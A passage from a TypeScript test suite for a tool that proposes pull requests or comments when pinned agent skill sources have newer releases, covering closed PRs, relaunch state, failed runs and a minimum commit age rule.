    const body = renderMarker({ source: SOURCE, ref: unit.to });
    h.github.seam.create({
      branch: BRANCH,
      base: "main",
      title: "closed by a maintainer",
      body,
      draft: false,
    });
    h.github.prs[0]!.state = "closed";
    h.relaunch();
    expect(await h.offered()).toEqual([]);
    expect(h.logged.at(-1)).toContain("a closed PR vetoed it");
  });

  function pushAsSomeoneElse(fx: Fixture): void {
    const other = fx.checkout(`origin/${BRANCH}`);
    write(other, { "NOTES.md": "a reviewer's note\n" });
    commitAll(other, "review tweak", { GIT_COMMITTER_EMAIL: "someone@example.com" });
    git(other, ["push", "--quiet", "origin", `HEAD:${BRANCH}`]);
  }

  async function savedNote(): Promise<{ h: Harness; note: SkillUnit }> {
    const fx = await fixture();
    fx.release(V1_4_0, "v1.4.0");
    const h = harness(fx);
    await h.cycle();
    pushAsSomeoneElse(fx);
    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nv2.1\n" }, "v1.4.1");
    h.clock.now = new Date(h.clock.now.getTime() + DAY);
    const [note] = await h.offered();
    expect(note).toMatchObject({ action: "notify", to: "v1.4.1" });
    return { h, note: note! };
  }

  test("opens a PR for the newer ref when the one to comment on has since closed", async () => {
    const { h, note } = await savedNote();
    h.github.prs[0]!.state = "closed";
    h.relaunch();
    const [unit] = await h.offered();
    expect(unit).toMatchObject({ action: "open", pr: null, to: note.to });
    expect(unit).not.toHaveProperty("github");
    await h.run(unit!);
    expect(h.github.prs[0]!.comments).toEqual([]);
    expect(h.github.prs.map((pr) => pr.state)).toEqual(["closed", "open"]);
    expect(parseMarker(h.github.prs[1]!.body)?.ref).toBe("v1.4.1");
  });

  test("drops a saved comment that was posted before the relaunch", async () => {
    const { h, note } = await savedNote();
    h.github.seam.comment(1, `<!-- phoebe-skills-newer source=${SOURCE} ref=${note.to} -->`);
    h.relaunch();
    expect(await h.offered()).toEqual([]);
    expect(h.logged.at(-1)).toContain("was already pointed out");
  });

  test("does not work an update again after its run failed", async () => {
    const { h, unit } = await offering();
    h.agent.pass = () => Promise.reject(new Error("the agent failed"));
    await expect(h.run(unit)).rejects.toThrow("the agent failed");
    h.relaunch();
    expect(await h.offered()).toEqual([]);
    expect(scans(h)).toBe(1);
  });

  test("offers an update again when it stopped the run, whatever finished meanwhile", async () => {
    const { fx, h, unit } = await offering();
    await h.cycle();
    pushAsSomeoneElse(fx);
    h.github.prs[0]!.body = "";
    const note: SkillUnit = {
      ...unit,
      ref: "skill-updates:acme/other",
      action: "notify",
      pr: h.github.seam.list(BRANCH)[0]!,
      github: { objectType: "pr", id: 1 },
    };
    const saved = JSON.parse(readFileSync(h.statePath, "utf8"));
    writeFileSync(h.statePath, JSON.stringify({ ...saved, kept: { unfinished: [unit, note] } }));

    h.relaunch();
    expect(await h.offered()).toEqual([unit, note]);
    const agentStarted = neverFinishes(h);
    void h.run(unit);
    await agentStarted;
    await h.run(note);
    expect(await h.offered()).toEqual([]);

    h.relaunch();
    expect(await h.offered()).toEqual([unit]);
  });

  test("repeats a scan it stopped partway, because the scan saves nothing until it ends", async () => {
    const fx = await fixture();
    const h = harness(fx);
    const savedDuringScan: boolean[] = [];
    const { list } = h.github.seam;
    h.github.seam.list = (branch) => {
      savedDuringScan.push(existsSync(h.statePath));
      return list(branch);
    };
    await h.offered();
    expect(savedDuringScan).toEqual([false]);
    expect(existsSync(h.statePath)).toBe(true);
  });

  test("scans again when the saved updates are not ones it can work", async () => {
    const { h, unit } = await offering();
    const saved = JSON.parse(readFileSync(h.statePath, "utf8"));
    writeFileSync(h.statePath, JSON.stringify({ ...saved, kept: { unfinished: [{ ref: "x" }] } }));
    h.relaunch();
    expect(await h.offered()).toEqual([unit]);
    expect(scans(h)).toBe(2);
    expect(h.logged.some((line) => line.startsWith(`could not read ${h.statePath}`))).toBe(true);
  });
});

describe("a SHA-pinned source", () => {
  const now = new Date("2026-11-17T00:00:00Z");
  const ago = (days: number) => new Date(now.getTime() - days * DAY);

  test("proposes the newest commit at least minAge old", async () => {
    const fx = await fixture({ pin: "commit", at: ago(30) });
    const mature = fx.release(
      { "skills/eng/alpha/SKILL.md": "# alpha\nmature\n" },
      undefined,
      ago(5),
    );
    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nyoung\n" }, undefined, ago(1));
    const h = harness(fx);

    const ran = await h.cycle();
    expect(ran.map((u) => [u.tag, u.to])).toEqual([[false, mature]]);
    const co = fx.checkout(`origin/${BRANCH}`);
    expect(readFileSync(join(co, ".agents/skills/alpha/SKILL.md"), "utf8")).toBe(
      "# alpha\nmature\n",
    );
    expect(lockAt(co)["alpha"]).toMatchObject({ commit: mature });
    expect(lockAt(co)["alpha"]!.ref).toBeUndefined();
    expect((await verifySkills(co)).every((r) => r.status === "matching")).toBe(true);
  });

  test("a commit SHA in `ref` follows the default branch, and the ref moves with the commit", async () => {
    const fx = await fixture({ pin: "sha", at: ago(30) });
    const mature = fx.release(
      { "skills/eng/alpha/SKILL.md": "# alpha\nmature\n" },
      undefined,
      ago(5),
    );
    const h = harness(fx);

    const ran = await h.cycle();
    expect(h.logged.filter((l) => l.includes("scan failed"))).toEqual([]);
    expect(ran.map((u) => [u.tag, u.to])).toEqual([[false, mature]]);
    const co = fx.checkout(`origin/${BRANCH}`);
    expect(lockAt(co)["alpha"]).toMatchObject({ ref: mature, commit: mature });
    expect((await verifySkills(co)).every((r) => r.status === "matching")).toBe(true);
  });

  test("proposes nothing while every newer commit is younger than minAge", async () => {
    const fx = await fixture({ pin: "commit", at: ago(30) });
    fx.release({ "skills/eng/alpha/SKILL.md": "# alpha\nyoung\n" }, undefined, ago(1));
    const h = harness(fx, { minAge: "3d" });
    expect(await h.cycle()).toEqual([]);
    expect(h.github.prs).toEqual([]);
  });
});
